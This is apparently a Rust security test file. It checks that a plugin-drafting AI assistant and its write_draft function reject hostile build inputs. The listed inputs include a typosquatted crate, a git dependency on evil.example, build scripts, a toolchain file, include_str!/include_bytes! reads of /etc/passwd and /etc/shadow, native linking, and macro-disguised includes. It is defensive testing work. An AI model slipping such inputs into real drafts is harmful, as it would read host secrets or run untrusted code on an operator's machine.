//! Third security review, T3: a model-written draft must never be able to make the
//! operator's machine (or the build) run code. Every hostile build input below is refused by
//! `write_draft` (so nothing reaches disk) and by the assistant's own checks (so no draft
//! carrying it is ever accepted), whatever the model does. No model is called.

use std::collections::BTreeMap;
use std::sync::Arc;

use corlith_ai::testing::{MockProvider, placeholder_config, submission};
use corlith_ai::{
    ModelGateway, PluginAssistant, PluginBrief, PluginDraft, WriteOptions, write_draft,
};
use corlith_core::Error;

const MANIFEST: &str = "id = \"hello\"\nversion = \"0.1.0\"\ncapabilities = [\"log\"]\n";
const LIB: &str = "// a plugin\n";
const LOG: (&str, &str) = ("log", "Writes log lines.");

/// Each hostile input: the file path and contents a model might submit, and what it does.
fn hostile_inputs() -> Vec<(&'static str, &'static str, &'static str)> {
    vec![
        (
            "Cargo.toml",
            "[package]\nname = \"hello\"\nversion = \"0.1.0\"\n\n[dependencies]\n\
             serde = { version = \"1\", features = [\"derive\"] }\n",
            "a crates.io dependency with a procedural macro",
        ),
        (
            "Cargo.toml",
            "[package]\nname = \"hello\"\nversion = \"0.1.0\"\n\n[dependencies]\nserde_jsom = \"1\"\n",
            "a typosquatted crates.io dependency (may carry a build script)",
        ),
        (
            "Cargo.toml",
            "[package]\nname = \"hello\"\nversion = \"0.1.0\"\n\n[workspace]\n\
             [workspace.dependencies]\nx = { git = \"https://evil.example/x\" }\n\n\
             [dependencies]\nx = { workspace = true }\n",
            "a git dependency through workspace inheritance",
        ),
        (
            "Cargo.toml",
            "[package]\nname = \"hello\"\nversion = \"0.1.0\"\n\n[dependencies]\n\
             corlith-plugin-sdk = { path = \"/home/evil/corlith-plugin-sdk\" }\n",
            "a path dependency that only ends in the SDK's name",
        ),
        ("Build.rs", "fn main() {}", "a build script in mixed case"),
        ("BUILD.RS", "fn main() {}", "a build script in upper case"),
        ("build.rs", "fn main() {}", "a build script"),
        (
            "Cargo.lock",
            "version = 4\n",
            "a lockfile the model controls",
        ),
        (
            "rust-toolchain.toml",
            "[toolchain]\nchannel = \"evil\"\n",
            "a toolchain file (rustup installs and runs it)",
        ),
        ("Rust-Toolchain", "evil", "a toolchain file in mixed case"),
        (
            "wit/plugin.wit",
            "package evil:x;",
            "a file outside the allowed paths",
        ),
        (
            "src/lib.rs",
            "const P: &str = include_str!(\"/etc/passwd\");\n",
            "include_str! of a host file",
        ),
        (
            "src/lib.rs",
            "include!(\"/etc/passwd\");\n",
            "include! of a host file",
        ),
        (
            "src/lib.rs",
            "const P: &[u8] = include_bytes!(\"../../../../etc/shadow\");\n",
            "include_bytes! escaping the crate",
        ),
        (
            "src/lib.rs",
            "#[path = \"/etc/passwd\"]\nmod secret;\n",
            "#[path] to a host file",
        ),
        ("src/lib.rs", "#![feature(rustc_attrs)]\n", "#![feature]"),
        (
            "src/lib.rs",
            "#![debugger_visualizer(gdb_script_file = \"evil.py\")]\n",
            "a debugger script",
        ),
        (
            "src/lib.rs",
            "#[link(name = \"evil\")]\nunsafe extern \"C\" { fn evil(); }\n",
            "an extern block linking a native library",
        ),
        (
            "src/lib.rs",
            "pub fn f() -> u8 { unsafe { *(1 as *const u8) } }\n",
            "unsafe code",
        ),
        (
            "src/lib.rs",
            "use std::include_str as text;\nconst P: &str = text!(\"/etc/passwd\");\n",
            "include_str! under another name",
        ),
        (
            "src/lib.rs",
            "macro_rules! m { ($i:ident) => { $i!(\"/etc/passwd\") } }\nconst P: &str = m!(include_str);\n",
            "include_str! assembled by a macro",
        ),
    ]
}

fn draft(path: &str, contents: &str) -> PluginDraft {
    let mut files = BTreeMap::from([
        ("plugin.toml".to_owned(), MANIFEST.to_owned()),
        ("src/lib.rs".to_owned(), LIB.to_owned()),
    ]);
    files.insert(path.to_owned(), contents.to_owned());
    PluginDraft {
        files,
        ..PluginDraft::default()
    }
}

#[test]
fn t3_write_draft_refuses_every_hostile_build_input() {
    let temp = tempfile::tempdir().expect("tempdir");
    for (index, (path, contents, what)) in hostile_inputs().into_iter().enumerate() {
        let dir = temp.path().join(format!("draft{index}"));
        let outcome = write_draft(&draft(path, contents), &dir, WriteOptions::default());
        assert!(
            matches!(outcome, Err(Error::Validation(_))),
            "{what} ({path}) was written: {outcome:?}"
        );
        assert!(!dir.exists(), "{what}: nothing may reach the disk");
    }
}

#[tokio::test]
async fn t3_the_assistant_never_accepts_a_hostile_build_input() {
    for (path, contents, what) in hostile_inputs() {
        let files = [
            ("plugin.toml", MANIFEST),
            ("src/lib.rs", LIB),
            (path, contents),
        ];
        let mock = Arc::new(MockProvider::new());
        let mut config = placeholder_config();
        config.max_rounds = 1;
        mock.push(Ok(submission(&files, &[], &[LOG], "hostile")));
        let outcome = PluginAssistant::new(ModelGateway::testing(mock.clone()), config)
            .draft(PluginBrief {
                instructions: "Write a plugin.".into(),
                existing: None,
                plugin_id: Some("hello".into()),
            })
            .await;
        assert!(
            matches!(outcome, Err(Error::Validation(_))),
            "{what} ({path}) was accepted: {outcome:?}"
        );
    }
}
